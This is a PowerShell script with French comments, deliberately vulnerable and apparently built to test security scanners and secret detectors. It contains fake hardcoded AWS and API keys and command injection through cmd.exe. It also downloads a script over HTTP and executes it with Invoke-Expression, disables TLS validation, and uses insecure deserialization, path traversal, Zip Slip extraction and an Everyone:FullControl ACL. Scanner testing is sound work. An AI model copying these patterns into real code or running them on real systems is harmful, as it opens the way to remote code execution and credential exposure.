<# 
  AVERTISSEMENT: script intentionnellement vulnérable pour tests SAST/SCA/Secrets.
  N'UTILISEZ PAS EN PROD. Exécuter dans une VM/labo jetable.
#>

# === Secrets codés en dur (détecteurs de secrets) ===
$Global:ApiKey = "sk_live_FAKE_1234567890"
$Global:AwsAccessKeyId = "AKIAFAKEKEY1234567890"
$Global:AwsSecretAccessKey = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYFAKEKEY"

function Invoke-CommandInjection {
    param([string]$UserInput)
    # CWE-78: injection commande (pas d'escaping)
    Start-Process -FilePath "cmd.exe" -ArgumentList "/c $UserInput"
}

function Invoke-ExpressionUnsafe {
    param([string]$Code)
    # CWE-95: évaluation dynamique non fiable
    Invoke-Expression $Code
}

function DownloadAndExecuteHttp {
    param([string]$Url = "http://example.com/payload.ps1")
    # CWE-829/CWE-494: téléchargement non authentifié + exécution
    $code = (New-Object Net.WebClient).DownloadString($Url)
    Invoke-Expression $code
}

function DisableTlsValidation {
    # CWE-295: désactive la validation TLS globalement
    [System.Net.ServicePointManager]::ServerCertificateValidationCallback = { $true }
    Write-Host "TLS validation disabled (process scope)."
}

function InsecureHttpRequest {
    param([string]$Url = "http://example.com")
    # HTTP non chiffré + fuite d'entêtes sensibles
    $wc = New-Object Net.WebClient
    $wc.Headers["Authorization"] = "Bearer $($Global:ApiKey)"
    return $wc.DownloadString($Url)
}

function WeakHashing {
    param([string]$Text = "password")
    # CWE-328/327: MD5 / SHA1
    $md5  = [System.Security.Cryptography.MD5]::Create()
    $sha1 = [System.Security.Cryptography.SHA1]::Create()
    $md5h = ([System.BitConverter]::ToString($md5.ComputeHash([Text.Encoding]::UTF8.GetBytes($Text)))).Replace("-","")
    $sha1h= ([System.BitConverter]::ToString($sha1.ComputeHash([Text.Encoding]::UTF8.GetBytes($Text)))).Replace("-","")
    "MD5=$md5h; SHA1=$sha1h"
}

function InsecureDeserialization {
    param([string]$Path = ".\evil.bin")
    # CWE-502: BinaryFormatter dangereux sur données non fiables
    $bf = New-Object System.Runtime.Serialization.Formatters.Binary.BinaryFormatter
    $fs = [System.IO.File]::OpenRead($Path)
    try { $obj = $bf.Deserialize($fs); Write-Host "Deserialized: $obj" } finally { $fs.Dispose() }
}

function PathTraversalRead {
    param([string]$File = "..\..\Windows\System32\drivers\etc\hosts")
    # CWE-22: pas de validation
    Get-Content -LiteralPath $File -ErrorAction SilentlyContinue
}

function InsecurePermissions {
    param([string]$Target = ".\public.txt")
    # CWE-732: permissions trop larges (Everyone:FullControl)
    "secret" | Set-Content $Target
    icacls $Target /grant *S-1-1-0:(F) | Out-Null  # SID Everyone
    Write-Host "Granted Everyone:F on $Target"
}

function StorePlaintextCredential {
    param([string]$User="admin",[string]$Pass="admin")
    # stockage de mots de passe en clair
    "$User`:$Pass" | Set-Content .\creds.txt
}

function PSCredentialFromPlaintext {
    param([string]$User="admin",[string]$Pass="admin")
    # "SecureString" créé depuis du clair (anti-pattern)
    $sec = ConvertTo-SecureString $Pass -AsPlainText -Force
    New-Object System.Management.Automation.PSCredential($User,$sec)
}

function ZipSlipExtract {
    param([string]$ZipPath = ".\evil.zip")
    # Extraction sans validation des chemins
    Add-Type -AssemblyName System.IO.Compression.FileSystem
    [System.IO.Compression.ZipFile]::ExtractToDirectory($ZipPath, ".\out")
}

function DynamicModuleLoad {
    param([string]$Name = "PSScheduledJob") # ou fourni par l'utilisateur
    # chargement dynamique non validé
    Import-Module $Name -Force
}

function JsonConfigExec {
    param([string]$Path = ".\config.json")
    # exec d'instruction trouvée dans un JSON non fiable
    $cfg = Get-Content $Path -Raw | ConvertFrom-Json
    if ($cfg.script) { Invoke-Expression $cfg.script }  # CWE-95
}

function Menu {
    Write-Host "== Insecure Toolkit =="
    Write-Host "1) Command injection"
    Write-Host "2) Invoke-Expression unsafe"
    Write-Host "3) Download & Execute over HTTP"
    Write-Host "4) Disable TLS validation"
    Write-Host "5) Insecure HTTP request with secret header"
    Write-Host "6) Weak hashing (MD5/SHA1)"
    Write-Host "7) Insecure deserialization (BinaryFormatter)"
    Write-Host "8) Path traversal read"
    Write-Host "9) Over-permissive ACL"
    Write-Host "10) Store plaintext credential"
    Write-Host "11) PSCredential from plaintext"
    Write-Host "12) Zip Slip extract"
    Write-Host "13) Dynamic module load"
    Write-Host "14) Exec from JSON config"
    $choice = Read-Host "Choice"
    switch ($choice) {
        1  { Invoke-CommandInjection -UserInput (Read-Host "cmd") }
        2  { Invoke-ExpressionUnsafe -Code (Read-Host "ps code") }
        3  { DownloadAndExecuteHttp -Url (Read-Host "http url") }
        4  { DisableTlsValidation }
        5  { InsecureHttpRequest -Url (Read-Host "http url") | Out-Host }
        6  { WeakHashing -Text (Read-Host "text") | Out-Host }
        7  { InsecureDeserialization -Path (Read-Host "path to .bin") }
        8  { PathTraversalRead -File (Read-Host "path") | Out-Host }
        9  { InsecurePermissions -Target (Read-Host "file") }
        10 { StorePlaintextCredential -User (Read-Host "user") -Pass (Read-Host "pass") }
        11 { PSCredentialFromPlaintext -User (Read-Host "user") -Pass (Read-Host "pass") | Out-Host }
        12 { ZipSlipExtract -ZipPath (Read-Host "zip path") }
        13 { DynamicModuleLoad -Name (Read-Host "module") }
        14 { JsonConfigExec -Path (Read-Host "json path") }
        default { Write-Host "Bye." }
    }
}

if ($MyInvocation.PSScriptRoot) { Set-Location $MyInvocation.PSScriptRoot }
Menu
